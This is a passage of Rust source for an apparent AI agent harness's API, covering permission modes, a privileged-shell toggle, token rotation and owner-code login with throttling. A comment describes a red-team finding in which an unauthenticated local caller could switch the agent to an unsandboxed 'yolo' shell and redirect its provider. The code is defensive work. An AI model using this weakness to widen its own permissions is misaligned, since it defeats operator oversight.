    state.persist_config().await;
    audit(
        &state,
        &audit_actor(&state, &headers),
        "goal_changed",
        "",
        if saved_goal.is_empty() { "cleared" } else { "set" },
    );
    Ok(Json(serde_json::json!({
        "status": "set",
        "goal": saved_goal,
        "goal_status": saved_status,
        "note": saved_note,
    })))
}

/// Automatically recover interrupted active sessions or active non-paused `/goal`
/// sessions after a harness restart/update.
pub fn spawn_boot_recovery(state: AppState) {
    tokio::spawn(async move {
        tokio::time::sleep(std::time::Duration::from_millis(250)).await;
        let (interrupted, conf) = {
            let ids = state.interrupted_on_boot.read().await.clone();
            let cfg = state.config.read().await.clone();
            (ids, cfg)
        };
        let has_active_goal = !conf.goal.trim().is_empty()
            && !conf.goal_status.eq_ignore_ascii_case("paused")
            && !conf.goal_status.eq_ignore_ascii_case("completed");

        let mut target_id = interrupted.first().cloned();
        if target_id.is_none() && has_active_goal && !conf.goal_session_id.trim().is_empty() {
            target_id = Some(conf.goal_session_id.clone());
        }
        let Some(sid) = target_id else {
            return;
        };
        if !state.ensure_session_loaded(&sid).await {
            return;
        }
        let notice = if !interrupted.is_empty() {
            "Recovered session after harness restart — resuming interrupted work."
        } else {
            "Recovered active standing goal session after harness restart — resuming."
        };
        state
            .emit_session_event(
                &sid,
                HarnessEvent::Warning {
                    message: notice.to_string(),
                },
            )
            .await;

        // API keys are optional: readiness comes from the shared predicate, so
        // a keyless base+model or a saved provider is resumed too.
        if !crate::config::has_usable_provider(&conf) {
            return;
        }
        // The same atomic gate the UI uses, so a recovery turn cannot start beside a
        // turn the operator launched by hand during the boot delay above.
        match state
            .begin_turn_exclusive(&sid, "", Vec::new(), Some("continue"), None, None)
            .await
        {
            crate::state::TurnStart::Started {
                prior_messages,
                steer_inbox,
                event_tx: bcast_tx,
                cancel_notify,
                project_id,
                ..
            } => {
                spawn_session_turn(
                    state,
                    sid,
                    "Continue from the automatic harness restart recovery checkpoint.".to_string(),
                    Vec::new(),
                    project_id,
                    prior_messages,
                    steer_inbox,
                    bcast_tx,
                    cancel_notify,
                    conf.mock_mode,
                    None,
                );
            }
            crate::state::TurnStart::AlreadyRunning | crate::state::TurnStart::NotFound => {}
        }
    });
}


#[derive(Deserialize, Default)]
pub struct UpdatePermissionsRequest {
    /// `safe` | `auto` | `autonomous` | `yolo` | `read_only`
    pub mode: Option<String>,
    pub bash_policy: Option<String>,
    pub file_write_policy: Option<String>,
    pub file_read_policy: Option<String>,
    pub web_policy: Option<String>,
    /// Per-tool overrides, merged into the existing rules. A tool named here
    /// beats the mode, whatever the mode is.
    #[serde(default)]
    pub tool_rules: Option<std::collections::HashMap<String, String>>,
}

/// `POST /api/security/permissions` - the only way to change the permission policy.
///
/// The policy is a security boundary, so `POST /api/config` deliberately ignores
/// it (a stale snapshot must not be able to turn the whole harness into
/// auto-approve). That left the Settings > Tools > Permissions control COMPLETELY
/// INERT: it saved, returned 200, and changed nothing - the pill moved and the
/// session's real policy did not. This endpoint is the explicit operator action
/// that makes the control real, and it echoes back what is actually in force so
/// the UI can verify instead of trusting.
pub async fn update_permissions(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    Json(mut payload): Json<UpdatePermissionsRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    // THE MOST DANGEROUS WRITE IN THE PRODUCT, and the one place the loopback
    // trust rule is worth narrowing.
    //
    // Wave 13, the red team round, measured exactly what a credential-less
    // LOOPBACK caller can do on an install that HAS accounts: set the permission
    // policy to `yolo`, add a provider pointing at an attacker's endpoint, mint an
    // admin invitation, and rewrite the standing goal. All of it, with no
    // credential at all, because `resolve_principal_inner` treats "nothing
    // presented, peer is loopback" as `LocalTrusted` with no `accounts_exist` term.
    //
    // That rule is load-bearing - it is how the tray's admin console drives the
    // loopback API - so removing it outright is a design change with a blast radius
    // across the whole auth system and every in-process test in the suite. But this
    // ONE route is different from the others: the console never calls it, the web
    // UI always carries a session when it does, and `yolo` hands the AGENT an
    // unjailed shell with no approval prompt. It is the one write where an
    // unattended local process has no legitimate business being the caller.
    //
    // So it is narrowed HERE, in the handler, rather than in the rule: when the
    // install has accounts and the caller presented nothing, refuse. A signed-in
    // operator, an API key with `manage_settings`, and the single-user (no
    // accounts) install are all unchanged.
    if account_count(&state) > 0 && session_token_from_headers(&headers).is_none() {
        return Err(ApiError::from((
            StatusCode::UNAUTHORIZED,
            "Changing the permission policy needs a signed-in session on this \
             install. A request from this machine with no credential is refused \
             rather than trusted: this route hands the agent an unjailed shell."
                .to_string(),
        )));
    }
    let parse_mode = |value: Option<String>| -> Result<Option<crate::config::PermissionMode>, ApiError> {
        match value.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
            None => Ok(None),
            Some(raw) => match raw.to_ascii_lowercase().as_str() {
                // `ask` is the word the product's own top-bar pill uses
                // ("Safe (Ask)"). The API that configures that pill must accept
                // the vocabulary the UI speaks, not just the serde variant names.
                "safe" | "ask" => Ok(Some(crate::config::PermissionMode::Safe)),
                "auto" => Ok(Some(crate::config::PermissionMode::Auto)),
                "autonomous" => Ok(Some(crate::config::PermissionMode::Autonomous)),
                "yolo" => Ok(Some(crate::config::PermissionMode::Yolo)),
                "read_only" | "readonly" => Ok(Some(crate::config::PermissionMode::ReadOnly)),
                other => Err(ApiError::from((
                        StatusCode::BAD_REQUEST,
                        format!("Unknown permission mode '{other}': expected safe, ask, auto, autonomous, yolo or read_only."),
                    ))),
            },
        }
    };
    let parse_policy = |value: Option<String>| -> Result<Option<PermissionLevel>, ApiError> {
        match value.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
            None => Ok(None),
            Some(raw) => match raw.to_ascii_lowercase().as_str() {
                "allow" => Ok(Some(PermissionLevel::Allow)),
                "ask" => Ok(Some(PermissionLevel::Ask)),
                "deny" => Ok(Some(PermissionLevel::Deny)),
                other => Err(ApiError::from((
                        StatusCode::BAD_REQUEST,
                        format!("Unknown permission level '{other}': expected allow, ask or deny."),
                    ))),
            },
        }
    };

    // Every field is PARSED before any is applied. Applying as it went left a
    // rejected request half-applied in memory: `{mode:"yolo", bash_policy:
    // "bogus"}` answered 400 with the mode already widened, and the widened
    // value was then persisted by whatever wrote the config next.
    let parsed_mode = parse_mode(payload.mode.clone())?;
    let parsed_bash = parse_policy(payload.bash_policy.clone())?;
    let parsed_write = parse_policy(payload.file_write_policy.clone())?;
    let parsed_read = parse_policy(payload.file_read_policy.clone())?;
    let parsed_web = parse_policy(payload.web_policy.clone())?;

    // The mode and the four group policies, exactly as before the per-tool rules
    // were added: all of them are optional, and an absent one is left alone
    // rather than reset to its default.
    {
        let mut conf = state.config.write().await;
        if let Some(mode) = parsed_mode {
            conf.permissions.mode = mode;
        }
        if let Some(policy) = parsed_bash {
            conf.permissions.bash_policy = policy;
        }
        if let Some(policy) = parsed_write {
            conf.permissions.file_write_policy = policy;
        }
        if let Some(policy) = parsed_read {
            conf.permissions.file_read_policy = policy;
        }
        if let Some(policy) = parsed_web {
            conf.permissions.web_policy = policy;
        }
    }

    // Per-tool overrides. `rules` already existed in the config but nothing could
    // set it, so the only way to pin `mcp_github__create_issue` to ask was to
    // hand-edit the config file - which the agent whose permissions are being
    // bounded is itself able to do.
    //
    // A rule can also be REMOVED by sending `"mode"` (or null) for that tool,
    // which returns it to whatever the global mode decides. Without this the
    // matrix was write-only: once a tool was pinned there was no way back
    // through the API, so an operator who pinned something speculatively had
    // to edit the config by hand to undo it.
    let mut rules_applied: Vec<(String, String)> = Vec::new();
    if let Some(rules) = payload.tool_rules.take() {
        // Validate the whole patch first, for the same reason as the group
        // policies above: one bad entry used to leave every entry before it
        // applied (HashMap order, so which ones was arbitrary) with no persist.
        let mut planned: Vec<(String, Option<PermissionLevel>)> = Vec::new();
        for (tool, raw_level) in rules {
            let tool = tool.trim().to_string();
            if tool.is_empty() {
                return Err(ApiError::from((
                    StatusCode::BAD_REQUEST,
                    "A tool rule's name must not be empty.".to_string(),
                )));
            }
            // Only the harness's own tool names and MCP server prefixes are
            // accepted: a rule for a tool that cannot exist would sit in the
            // config looking like a decision that had been made.
            if !crate::plugins::is_builtin_tool_name(&tool)
                && !tool.starts_with("mcp_")
                && !tool.starts_with("custom_")
                && tool != "mcp"
            {
                return Err(ApiError::from((
                    StatusCode::BAD_REQUEST,
                    format!(
                        "'{}' is not a known tool name. Use a builtin tool, an `mcp_*` name, or `custom_*`.",
                        tool
                    ),
                )));
            }
            // "mode" is the UI's word for "no rule, let the mode decide". An empty value
            // (null, or "" from a cleared control) means the same thing.
            let cleaned = raw_level.as_str().trim();
            if cleaned.is_empty() || cleaned.eq_ignore_ascii_case("mode")
                || cleaned.eq_ignore_ascii_case("global")
                || cleaned.eq_ignore_ascii_case("auto")
            {
                planned.push((tool, None));
            } else if let Some(level) = parse_policy(Some(raw_level.clone()))? {
                planned.push((tool, Some(level)));
            }
        }
        let mut conf = state.config.write().await;
        for (tool, level) in planned {
            match level {
                None => {
                    conf.permissions.rules.remove(&tool);
                    rules_applied.push((tool, "mode".to_string()));
                }
                Some(level) => {
                    conf.permissions.rules.insert(tool.clone(), level);
                    rules_applied.push((tool, level.as_str().to_string()));
                }
            }
        }
        drop(conf);
        state.persist_config().await;
    }

    let effective = {
        let conf = state.config.read().await;
        (
            conf.permissions.mode.as_str().to_string(),
            conf.permissions.bash_policy.as_str().to_string(),
            conf.permissions.file_write_policy.as_str().to_string(),
            conf.permissions.file_read_policy.as_str().to_string(),
            conf.permissions.web_policy.as_str().to_string(),
            conf.permissions.rules.clone(),
        )
    };
    state.bump_config_revision().await;
    state.persist_config().await;
    let mut rules_out: serde_json::Map<String, serde_json::Value> = serde_json::Map::new();
    for (k, v) in &effective.5 {
        rules_out.insert(k.clone(), serde_json::Value::String(v.as_str().to_string()));
    }
    // The permission policy is a security boundary, so every change to it
    // gets a row naming what moved.
    let changes = collect_permission_changes(&rules_applied, &effective);
    if !changes.is_empty() {
        audit(&state, &audit_actor(&state, &headers), "permissions_changed", "", &changes);
    }
    Ok(Json(serde_json::json!({
        "status": "saved",
        "permissions": {
            "mode": effective.0,
            "bash_policy": effective.1,
            "file_write_policy": effective.2,
            "file_read_policy": effective.3,
            "web_policy": effective.4,
            "rules": rules_out,
        }
    })))
}

/// `GET /api/security/policies` - the policy each tool would actually run under.
///
/// The mode and the four group policies describe an INTENT; this reports the
/// RESOLUTION, tool by tool, with the tier it came from. An operator looking at
/// "Autonomous" cannot tell whether a freshly-registered MCP tool asks or runs,
/// and that is exactly the question that matters. Reading it off the registry
/// also means it stays correct as tools are added.
pub async fn list_effective_policies(State(state): State<AppState>) -> Json<serde_json::Value> {
    let conf = state.config.read().await;
    let registry = state.registry.read().await;
    let mut tools: Vec<serde_json::Value> = Vec::new();
    for contract in registry.get_contracts() {
        let name = contract.name.clone();
        let level = conf
            .permissions
            .policy_for_contract(&name, &contract.permission_level);
        tools.push(serde_json::json!({
            "name": name,
            "tier": contract.permission_level.as_str(),
            "category": contract.category,
            "policy": level.as_str(),
            // True when a per-tool rule is what decided it, so the UI can show
            // "pinned" rather than implying the mode chose it.
            "pinned": conf.permissions.rules.contains_key(&name),
        }));
    }
    tools.sort_by(|a, b| {
        a.get("name").and_then(|v| v.as_str()).unwrap_or("")
            .cmp(b.get("name").and_then(|v| v.as_str()).unwrap_or(""))
    });
    Json(serde_json::json!({
        "mode": conf.permissions.mode.as_str(),
        "group_policies": {
            "bash_policy": conf.permissions.bash_policy.as_str(),
            "file_write_policy": conf.permissions.file_write_policy.as_str(),
            "file_read_policy": conf.permissions.file_read_policy.as_str(),
            "web_policy": conf.permissions.web_policy.as_str(),
        },
        "rules": conf.permissions.rules,
        "tools": tools,
    }))
}

#[derive(Deserialize)]
pub struct UpdatePinRequest {
    pub pin: String,
}

/// `POST /api/security/update-pin` - set or clear the updater's version pin.
///
/// A pin is authoritative: one pointing at an OLD release makes the updater
/// install it (a silent downgrade) and one equal to the running version
/// suppresses updates entirely, which is why `POST /api/config` ignores it. The
/// Settings field therefore needs a real endpoint of its own - it validated and
/// toasted success on a value the server silently dropped.
pub async fn update_pin(
    State(state): State<AppState>,
    Json(payload): Json<UpdatePinRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let pin = payload.pin.trim().to_string();
    if !pin.is_empty() && !crate::updater::is_valid_version_pin(&pin) {
        return Err(ApiError::from((            StatusCode::BAD_REQUEST,
            format!("Invalid version pin '{pin}': expected a dotted version such as 1.2.3 (optionally v-prefixed)."),)));
    }
    {
        let mut conf = state.config.write().await;
        // Store the normalized form (`1.1.5`, not `v1.1.5`) so the config, the UI
        // and the updater all agree on what is pinned.
        conf.update_pin_version = if pin.is_empty() {
            String::new()
        } else {
            crate::updater::normalize_version(&pin)
        };
    }
    state.bump_config_revision().await;
    state.persist_config().await;
    let pin = { state.config.read().await.update_pin_version.clone() };
    Ok(Json(serde_json::json!({
        "status": "saved",
        "update_pin_version": pin,
        "pinned": !pin.is_empty(),
    })))
}

/// `POST /api/security/token` - rotate the API bearer token at runtime.
///
/// Rotation is a legitimate, required operation (a leaked token must be
/// revocable with no restart), so it lives here rather than being blocked
/// outright: `merge_config_update` preserves `auth_token` from a whole-config
/// snapshot so one stale payload cannot blank it, and this endpoint is the only
/// way to change it - an explicit operator action that re-reads the live token
/// source immediately.
pub async fn rotate_auth_token(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    Json(payload): Json<RotateTokenRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let token = payload.token.trim().to_string();
    // An empty token disables auth entirely; refuse that through this endpoint
    // so a typo cannot silently strip the guard off every route.
    if token.is_empty() {
        return Err(ApiError::from((            StatusCode::BAD_REQUEST,
            "A token cannot be empty. Set HARNESS_AUTH_TOKEN to change how auth is configured."
                .to_string(),)));
    }
    {
        let mut conf = state.config.write().await;
        conf.auth_token = token;
    }
    state.bump_config_revision().await;
    state.persist_config().await;
    // A rotated token is the most consequential config change in the product -
    // every existing bearer stops working at once - so it gets a row.
    audit(&state, &audit_actor(&state, &headers), "auth_token_rotated", "", "");
    Ok(Json(serde_json::json!({ "status": "rotated" })))
}

/// `POST /api/security/privileged-shell` - explicitly opt in/out of the
/// uncontained `bash` tool.
///
/// This is deliberately a dedicated endpoint rather than a config field:
/// `POST /api/config` carries a whole snapshot, and a stale tab (or a replayed
/// payload) must never silently hand the agent an unjailed shell. Toggling it
/// re-registers the tool registry immediately, so no restart is needed.
pub async fn set_privileged_shell(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    Json(payload): Json<PrivilegedShellRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    {
        let mut conf = state.config.write().await;
        conf.allow_privileged_shell = payload.enabled;
    }
    state.bump_config_revision().await;
    state.reload_plugins().await;
    state.persist_config().await;
    // Enabling the uncontained shell is the single most dangerous setting in
    // the product; it gets a row that says who and when.
    audit(&state, &audit_actor(&state, &headers), "privileged_shell",
        if payload.enabled { "enabled" } else { "disabled" }, "");
    Ok(Json(serde_json::json!({
        "allow_privileged_shell": payload.enabled,
        "warning": if payload.enabled {
            "The bash tool runs with full machine privileges and is NOT sandboxed."
        } else {
            ""
        }
    })))
}
// ============================================================================
// Accounts: login, logout, who-am-I, setup and account administration
// ============================================================================
//
// The whole surface is deliberately small. Everything an account can do is
// already gated by `route_capability` in the middleware, so these handlers only
// need to: prove who you are once, hand out a token, and let an admin manage the
// accounts. Putting per-route permission logic in handlers instead would mean
// seventy-odd places to keep in sync.

/// `GET /api/auth/setup` - does this install need a first account?
///
/// Unauthenticated on purpose: the UI has to be able to ask before it can show
/// a login form. The answer is a boolean and nothing else, so it leaks nothing
/// about a machine that has not set up accounts yet.
///
/// The count was in the body until round 24: "accounts_exist" is what the UI
/// switches on, but `account_count` turned this into a free installation census
/// for anyone who can reach the port - how many accounts, and whether a static
/// bearer is configured - with no credential and no rate limit, because it is not
/// on the throttled path. A boolean answers the UI's question exactly.
pub async fn auth_needs_setup(State(state): State<AppState>) -> Json<serde_json::Value> {
    let count = state.db.as_ref().map(|d| d.count_accounts().unwrap_or(0)).unwrap_or(0);
    // `owner_code` says an owner code is OUTSTANDING on this install - generated
    // and not yet redeemed. It says nothing about which code, and nothing about
    // a machine that has never generated one beyond 'it has none'.
    let owner_code = state.db.as_ref().map(|d| d.has_owner_code()).unwrap_or(false);
    Json(serde_json::json!({
        "accounts_exist": count > 0,
        "owner_code": owner_code,
    }))
}

#[derive(Deserialize)]
pub struct LoginRequest {
    pub username: String,
    pub password: String,
}

/// The key the owner door is throttled under.
///
/// FIXED, not caller-chosen. A per-username or per-IP key is an attacker-chosen
/// key: an attacker rotates the value and gets a fresh budget each time, so the
/// throttle measures nothing. The owner code is one credential on one install, so
/// there is exactly one key worth remembering.
const OWNER_THROTTLE_KEY: &str = "__owner__";

/// The owner door's throttle, in its own state module.
///
/// The same SHAPE as `login_throttle` and deliberately not the same STATE: a
/// door that refuses on a wrong username must not be able to burn the budget of
/// the account login path, and vice versa. Two credentials, two budgets.
mod owner_throttle {
    use std::collections::HashMap;
    use std::sync::Mutex;
    use std::time::{Duration, Instant};

    pub const MAX_FAILURES: u32 = 10;
    pub const WINDOW: Duration = Duration::from_secs(15 * 60);
    pub const LOCKOUT: Duration = Duration::from_secs(15 * 60);
    const MAX_ENTRIES: usize = 4096;

    #[derive(Default)]
    struct State {
        entries: HashMap<String, (u32, Instant, Instant)>,
    }

    static STATE: std::sync::OnceLock<Mutex<State>> = std::sync::OnceLock::new();

    fn state() -> &'static Mutex<State> {
        STATE.get_or_init(|| Mutex::new(State::default()))
    }

    pub fn check(key: &str) -> u64 {
        let k = key.to_string();
        let Ok(guard) = state().lock() else { return 0 };
        let Some((fails, _first, last)) = guard.entries.get(&k) else {
            return 0;
        };
        if *fails < MAX_FAILURES || last.elapsed() > LOCKOUT {
            return 0;
        }
        (LOCKOUT - last.elapsed()).as_secs()
    }

    pub fn record_failure(key: &str) -> bool {
        let k = key.to_string();
        let Ok(mut guard) = state().lock() else { return false };
        let now = Instant::now();
        let entry = guard.entries.entry(k).or_insert((0, now, now));
        if now.duration_since(entry.1) > WINDOW {
            *entry = (1, now, now);
            return false;
        }
        entry.0 += 1;
        entry.2 = now;
        if entry.0 >= MAX_FAILURES {
            return true;
        }
        if guard.entries.len() > MAX_ENTRIES {
            if let Some(oldest) = guard
                .entries
                .iter()
                .min_by_key(|(_, (_, _, last))| *last)
                .map(|(k, _)| k.clone())
            {
                guard.entries.remove(&oldest);
            }
        }
        false
    }

    pub fn record_success(key: &str) {
        let k = key.to_string();
        let Ok(mut guard) = state().lock() else { return };
        guard.entries.remove(&k);
    }

    #[cfg(test)]
    mod tests {
        use super::*;

        /// The mechanism, exercised on a DISTINCT key so the real
        /// `OWNER_THROTTLE_KEY` budget is not burned for every other test in
        /// this process - the pre-existing login test is already flaky for
        /// exactly that reason.
        #[test]
        fn a_distinct_key_counts_failures_into_a_lockout() {
            let key = "owner-throttle-test-key";
            record_success(key);
            for _ in 0..(MAX_FAILURES - 1) {
                record_failure(key);
            }
            assert_eq!(check(key), 0, "below the threshold a redemption must still be allowed");
            record_failure(key);
            assert!(check(key) > 0, "reaching the threshold must lock the door");
            record_success(key);
            assert_eq!(check(key), 0, "a successful redemption clears the counter");
        }
    }
}

#[derive(Deserialize)]
pub struct OwnerCodeRequest {
    pub code: String,
}

/// `POST /api/auth/owner` - redeem the 24-digit owner code for a session.
///
/// The code is the standing LOCAL proof of ownership, so this door issues an
/// administrator. It is public exactly like `POST /api/auth/login` is - a door
/// that requires a session before you can sign in is not a door - and it is
/// throttled under a FIXED key rather than a caller-chosen one, which is the
/// only shape of key an attacker cannot rotate (see `OWNER_THROTTLE_KEY`).
///
/// Every failure answers the SAME 401 with the SAME message. "No code minted",
/// "wrong code" and "wrong length" are indistinguishable here for the same
/// reason `auth_login` refuses to say them apart: three different answers turn
/// this into a 24-digit oracle that reports its own progress.
/// True when the request arrived from the loopback interface.
///
/// The peer comes from `ConnectInfo`, NOT from `X-Forwarded-For`, which is
/// forgeable. An ABSENT `ConnectInfo` fails CLOSED: a router built without
/// `into_make_service_with_connect_info` carries no peer at all, and that must
/// never read as local.
fn request_is_loopback(peer: Option<ConnectInfo<std::net::SocketAddr>>) -> bool {
    match peer {
        Some(ConnectInfo(addr)) => crate::web::security::peer_is_loopback(addr.ip()),
        None => false,
    }
}

pub async fn auth_owner(
    State(state): State<AppState>,
    peer: Option<ConnectInfo<std::net::SocketAddr>>,
    Json(payload): Json<OwnerCodeRequest>,
) -> Result<Response, ApiError> {
    const GENERIC: &str = "Incorrect owner code.";
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((
            StatusCode::SERVICE_UNAVAILABLE,
            "No account database on this installation.".to_string(),
        )));
    };
    let _ = db.prune_expired_sessions();

    // LOOPBACK ONLY, and the refusal is INDISTINGUISHABLE from a wrong code: the
    // code is minted on the machine and shown over a loopback-only channel, so
    // letting it be redeemed from anywhere would leave the door open to anyone
    // who ever saw it on a screen. Telling a remote caller "not you, remote"
    // would turn this endpoint into an oracle for the peer rule.
    //
    // This refusal deliberately does NOT touch the throttle. A remote caller
    // can never redeem a code, so counting their attempts buys no protection -
    // and the throttle is global, so counting them would let an unauthenticated
    // remote flood keep the LOCAL owner locked out of their own recovery door
    // forever, one request inside each lockout window.
    if !request_is_loopback(peer) {
        return Err(ApiError::from((StatusCode::UNAUTHORIZED, GENERIC.to_string())));
    }

    let wait = owner_throttle::check(OWNER_THROTTLE_KEY);
    if wait > 0 {
        return Err(ApiError::from((
            StatusCode::TOO_MANY_REQUESTS,
            format!("Too many failed attempts. Try again in {} seconds.", wait),
        )));
    }

    // Captured BEFORE the redemption, because `redeem_owner_code` clears the
    // per-instance holder on success: the caller who just redeemed is the one
    // party the plaintext is still useful to, and every LATER reader - the local
    // display channel included - must find it gone.
    let redeemed_plaintext = db.owner_code_for_local_display();

    // Normalised first, so a code pasted with separators still works, and a
    // wrong one simply fails to match rather than matching something else.
    // The code is single-use: `redeem_owner_code` verifies and consumes it in one lock hold.
    if !db.redeem_owner_code(&payload.code) {
        owner_throttle::record_failure(OWNER_THROTTLE_KEY);
        return Err(ApiError::from((StatusCode::UNAUTHORIZED, GENERIC.to_string())));
    }
    owner_throttle::record_success(OWNER_THROTTLE_KEY);

    // The owner account. Created on demand, and found again by NAME on every
    // later redemption, so the row is stable rather than duplicated on each
    // sign-in. Its password is a long random string that is never shown to
    // anyone: the code, not the password, is the door.
    const OWNER_USERNAME: &str = "owner";
    let account = match db.find_account_by_username(OWNER_USERNAME) {
        Ok(Some((existing, _))) => existing,
        // A random password, never displayed: nobody signs in as `owner` with a
        // password, they redeem the code.
        _ => {
            let secret = crate::accounts::generate_session_token();
            let hash = crate::accounts::hash_password(&secret)
                .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
            // An EMPTY scope: the owner may use every server.
            match db.create_scoped_account(OWNER_USERNAME, &hash, crate::accounts::AccountRole::Admin, Vec::new()) {
                Ok(acct) => acct,
                // Raced with another redemption, or the row was deleted between
                // the lookup and the insert. Re-read rather than failing.
                Err(_) => db
                    .find_account_by_username(OWNER_USERNAME)
                    .ok()
                    .flatten()
                    .map(|(a, _)| a)
                    .ok_or_else(|| {
                        ApiError::from((
                            StatusCode::INTERNAL_SERVER_ERROR,
                            "Could not establish the owner account.".to_string(),
                        ))
                    })?,
            }
        }
    };
    // The id the INSERT minted (an `acct-<random>` id like every other account)
    // is used as-is, and the row is located by username next time, so the owner
    // does not accumulate one account per redemption.
    // The session is minted exactly the way `auth_login` mints one: a fresh raw
    // token, its digest stored, and the standard TTL.
    let token = crate::accounts::generate_session_token();
    let digest = crate::accounts::session_token_digest(&token);
    db.create_session(&account.id, &digest, crate::accounts::SESSION_TTL_SECS)
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    let _ = db.touch_account_login(&account.id);
    audit(&state, "owner", "owner_code_redeemed", OWNER_USERNAME, "");

    let mut body = serde_json::json!({
        "token": token,
        "account": account_json(&account),
        "expires_in_secs": crate::accounts::SESSION_TTL_SECS,
    });
    // The plaintext ONLY if THIS process generated the code. On a restart the
    // digest is all that survives, so the field is omitted rather than sent as
    // null: null would read as "there is no code" rather than "this process
    // cannot show it". Read BEFORE the redemption consumed it - see above.
    if let Some(code) = redeemed_plaintext {
        body["owner_code_plaintext"] = serde_json::json!(code);
    }

    let mut resp = Json(body).into_response();
    // The same cookie `auth_login` sets, so the freshly-signed-in owner is not
    // asked for a token the next page load.
    let cookie = format!(
        "harness_session={}; HttpOnly; SameSite=Strict; Path=/; Max-Age={}",
        token,
        crate::accounts::SESSION_TTL_SECS
    );
    if let Ok(value) = axum::http::HeaderValue::from_str(&cookie) {
        resp.headers_mut().insert(axum::http::header::SET_COOKIE, value);
    }
    Ok(resp)
}

/// `GET /api/auth/owner-code` - the machine-local display channel.
///
/// **Loopback only, and it fails closed.** The peer address comes from
/// `ConnectInfo` and from nothing the client sent: no header can claim to be
/// local. A router built without `into_make_service_with_connect_info` carries
/// no peer at all, and that is NOT treated as local - it is treated as remote,
/// so a mis-wired router answers `null` rather than a live credential.
///
/// `code` is the plaintext only when THIS process minted or rotated it. After a
/// restart the digest is all that survives, so `code` is `null` while `exists`
/// stays `true`: the honest answer is "rotate to issue a new one", not "the old
/// one is recoverable".
pub async fn auth_owner_code(
    State(state): State<AppState>,
    peer: Option<ConnectInfo<std::net::SocketAddr>>,
) -> Json<serde_json::Value> {
    let from_loopback = request_is_loopback(peer);
    let Some(db) = state.db.as_ref() else {
        return Json(serde_json::json!({ "code": null, "exists": false }));
    };
    let exists = db.has_owner_code();
    let code = if from_loopback {
        db.owner_code_for_local_display()
    } else {
        None
    };
    Json(serde_json::json!({ "code": code, "exists": exists }))
}

/// `POST /api/auth/owner-code/generate` - issue an owner code.
///
/// LOOPBACK ONLY, because this is what 'generated locally' means: the code is
/// created on the machine that runs the harness and shown once, on the machine.
/// There is no other write path to the credential.
///
/// Generating replaces any outstanding code, so a code that leaked while it was
/// still unredeemed stops working the moment a new one is issued.
pub async fn auth_owner_generate(
    State(state): State<AppState>,
    peer: Option<ConnectInfo<std::net::SocketAddr>>,
    headers: axum::http::HeaderMap,
) -> Result<Json<serde_json::Value>, ApiError> {
    if !request_is_loopback(peer) {
        return Err(ApiError::from((
            StatusCode::UNAUTHORIZED,
            "The owner code can only be generated on the machine running the harness.".to_string(),
        )));
    }
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((
            StatusCode::SERVICE_UNAVAILABLE,
            "No account database on this installation.".to_string(),
        )));
    };
    let code = db
        .generate_owner_code()
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    audit(
        &state,
        &audit_actor(&state, &headers),
        "owner_code_generated",
        "",
        "an owner code was issued on this machine",
    );
    Ok(Json(serde_json::json!({ "code": code })))
}

/// The key the reference-token door is throttled under.
///
/// FIXED, for the same reason `OWNER_THROTTLE_KEY` is: a per-token or per-peer key
/// is an attacker-chosen key. An attacker spraying distinct tokens rotates the
/// value and gets a fresh budget each time, so the throttle measures nothing -
/// which is the one thing a guess-heavy door must never be able to do.
const REFERENCE_THROTTLE_KEY: &str = "__reference__";

/// The reference door's throttle, in its own state module.
///
/// The same SHAPE as `login_throttle` and `owner_throttle` and deliberately not
/// the same STATE: a flood against the invitation door must not be able to burn
/// the budget of the account login path or of the owner code, and vice versa.
/// Three credentials, three budgets.
mod reference_throttle {
    use std::collections::HashMap;
    use std::sync::Mutex;
    use std::time::{Duration, Instant};

    pub const MAX_FAILURES: u32 = 10;
    pub const WINDOW: Duration = Duration::from_secs(15 * 60);
    pub const LOCKOUT: Duration = Duration::from_secs(15 * 60);
    const MAX_ENTRIES: usize = 4096;

    #[derive(Default)]
    struct State {
        entries: HashMap<String, (u32, Instant, Instant)>,
    }

    static STATE: std::sync::OnceLock<Mutex<State>> = std::sync::OnceLock::new();

    fn state() -> &'static Mutex<State> {
        STATE.get_or_init(|| Mutex::new(State::default()))
    }

    pub fn check(key: &str) -> u64 {
        let k = key.to_string();
        let Ok(guard) = state().lock() else { return 0 };
        let Some((fails, _first, last)) = guard.entries.get(&k) else {
            return 0;
        };
        if *fails < MAX_FAILURES || last.elapsed() > LOCKOUT {
            return 0;
        }
        (LOCKOUT - last.elapsed()).as_secs()
    }

    pub fn record_failure(key: &str) -> bool {
        let k = key.to_string();
        let Ok(mut guard) = state().lock() else { return false };
        let now = Instant::now();
        let entry = guard.entries.entry(k).or_insert((0, now, now));
        if now.duration_since(entry.1) > WINDOW {
            *entry = (1, now, now);
            return false;
        }
        entry.0 += 1;
        entry.2 = now;
        if entry.0 >= MAX_FAILURES {
            return true;
        }
        if guard.entries.len() > MAX_ENTRIES {
            if let Some(oldest) = guard
                .entries
                .iter()
                .min_by_key(|(_, (_, _, last))| *last)
                .map(|(k, _)| k.clone())
            {
                guard.entries.remove(&oldest);
            }
        }
        false
    }

    pub fn record_success(key: &str) {
        let k = key.to_string();
        let Ok(mut guard) = state().lock() else { return };
        guard.entries.remove(&k);
    }

    #[cfg(test)]
    mod tests {
        use super::*;

        /// The mechanism, on a DISTINCT key so the real
        /// `REFERENCE_THROTTLE_KEY` budget is not burned for the other tests in
        /// this process - the same isolation the owner throttle's test uses.
        #[test]
        fn a_distinct_key_counts_failures_into_a_lockout() {
            let key = "reference-throttle-test-key";
            record_success(key);
            for _ in 0..(MAX_FAILURES - 1) {
                record_failure(key);
            }
            assert_eq!(check(key), 0, "below the threshold a redemption must still be allowed");
            record_failure(key);
            assert!(check(key) > 0, "reaching the threshold must lock the door");
            record_success(key);
            assert_eq!(check(key), 0, "a successful redemption clears the counter");
        }
    }
}

#[derive(Deserialize)]
